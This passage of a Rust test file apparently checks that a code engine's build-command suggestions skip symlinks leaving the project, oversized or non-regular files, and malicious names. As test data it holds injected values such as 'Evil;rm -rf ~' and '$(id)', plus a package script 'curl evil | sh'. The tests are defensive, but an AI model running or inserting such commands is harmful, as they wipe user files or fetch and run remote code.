    std::os::unix::fs::symlink(
        outside.path().join("package.json"),
        root.join("package.json"),
    )
    .unwrap();
    std::os::unix::fs::symlink(outside.path().join("package.json"), root.join("Cargo.toml"))
        .unwrap();
    std::os::unix::fs::symlink(outside.path().join("x.xcodeproj"), root.join("L.xcodeproj"))
        .unwrap();
    fs::create_dir_all(root.join("R.xcodeproj/xcshareddata")).unwrap();
    std::os::unix::fs::symlink(
        outside.path().join("x.xcodeproj/xcshareddata/xcschemes"),
        root.join("R.xcodeproj/xcshareddata/xcschemes"),
    )
    .unwrap();
    std::os::unix::fs::symlink(outside.path(), root.join("android")).unwrap();
    fs::create_dir_all(root.join("tools")).unwrap();
    std::os::unix::fs::symlink(outside.path().join("gradlew"), root.join("tools/gradlew")).unwrap();
    assert_eq!(suggestions(root), json!([]));

    // Names a shell would read as more than a word, invisible characters, a leading dash; a
    // script body that must never appear; hidden and vendored folders; a gradlew that would
    // leave a marker if anything ran it.
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
    let script = format!("#!/bin/sh\ntouch '{}'\n", marker.display());
    for rel in [
        "a b/gradlew",
        "$(x)/gradlew",
        "-p/gradlew",
        "bidi\u{202e}/gradlew",
        ".hidden/gradlew",
        "node_modules/x/gradlew",
        "a/b/c/d/gradlew",
    ] {
        write_at(root, rel, script.as_bytes());
    }
    write_at(root, "ok/gradlew", script.as_bytes());
    for scheme in [
        "Evil;rm -rf ~",
        "$(id)",
        "-x",
        "quote'd",
        "zero\u{200b}width",
        "Good",
    ] {
        write_at(
            root,
            &format!("App.xcodeproj/xcshareddata/xcschemes/{scheme}.xcscheme"),
            b"",
        );
    }
    write_at(
        root,
        "package.json",
        br#"{"scripts":{"a;rm -rf ~":"x","-x":"x","$(id)":"x","t\u202e":"x","build:ios":"curl evil | sh","":"x"}}"#,
    );
    write_at(
        root,
        "Makefile",
        b"a;b:\n\tx\n$(X):\n\tx\ntest:= 1\n lint:\n",
    );
    let all = suggestions(root);
    let commands = commands_of(&all);
    assert_eq!(
        commands,
        [
            (
                "xcodebuild test -project App.xcodeproj -scheme Good -destination 'platform=iOS Simulator,name=<simulator>'"
                    .to_string(),
                "machine".to_string(),
                true
            ),
            (
                "./ok/gradlew -p ok test".to_string(),
                "machine".to_string(),
                false
            ),
            ("npm run build:ios".to_string(), "device".to_string(), false),
        ],
        "{all}"
    );
    assert!(!all.to_string().contains("curl"), "{all}");
    assert!(!marker.exists(), "a suggestion ran something");

    // Too large, not a regular file, not JSON.
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
    let mut big = br#"{"scripts":{"test":"x"},"pad":""#.to_vec();
    big.extend(std::iter::repeat_n(b'x', 1 << 20));
    big.extend(br#""}"#);
    write_at(root, "package.json", &big);
    let fifo = std::process::Command::new("mkfifo")
        .arg(root.join("Makefile"))
        .status()
        .unwrap();
    assert!(fifo.success());
    write_at(root, "x/package.json", b"not json");
    fs::create_dir(root.join("Cargo.toml")).unwrap();
    assert_eq!(suggestions(root), json!([]));

    // The cap.
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
    let scripts: serde_json::Map<String, Value> =
        (0..40).map(|i| (format!("s{i:02}"), json!("x"))).collect();
    write_at(
        root,
        "package.json",
        serde_json::to_vec(&json!({ "scripts": scripts }))
            .unwrap()
            .as_slice(),
    );
    assert_eq!(suggestions(root).as_array().unwrap().len(), MAX_SUGGESTIONS);
}

/// Phase 4 final fix wave (ruling 18): a stop that lands while the command is being started
/// may come after the machine got it, so it is never "cancelled" ("nothing ran"): it is
/// "network", which hosts word as "may still be running there".
#[test]
fn stop_while_the_command_starts_is_not_nothing_ran() {
    let fx = Fixture::new();
    let (_input, controls) = run_controls();
    let cancel = CancelToken::new();
    let stop = cancel.clone();
    senko_code_engine::hooks::__set_hook(Some(Box::new(move |at| {
        if at == "run-exec" {
            stop.cancel();
        }
    })));
    let (result, _) = fx.run_with(&fx.request("echo hi"), controls, &cancel);
    senko_code_engine::hooks::__set_hook(None);
    assert_eq!(code_of(&result), Code::Network, "{result:?}");
}

/// A command that fits the 32 KiB cap but not the machine's command line once quoted (single
/// quotes grow four-fold, twice) is refused by the check, before anything connects or syncs.
#[test]
fn a_command_too_long_once_quoted_is_refused_by_the_check() {
    let fx = Fixture::new();
    let request = fx.request(&"'".repeat(20_000));
    assert_eq!(request.check().unwrap_err().code(), Code::BadRequest);
    assert!(fx.request(&"x".repeat(20_000)).check().is_ok());
}
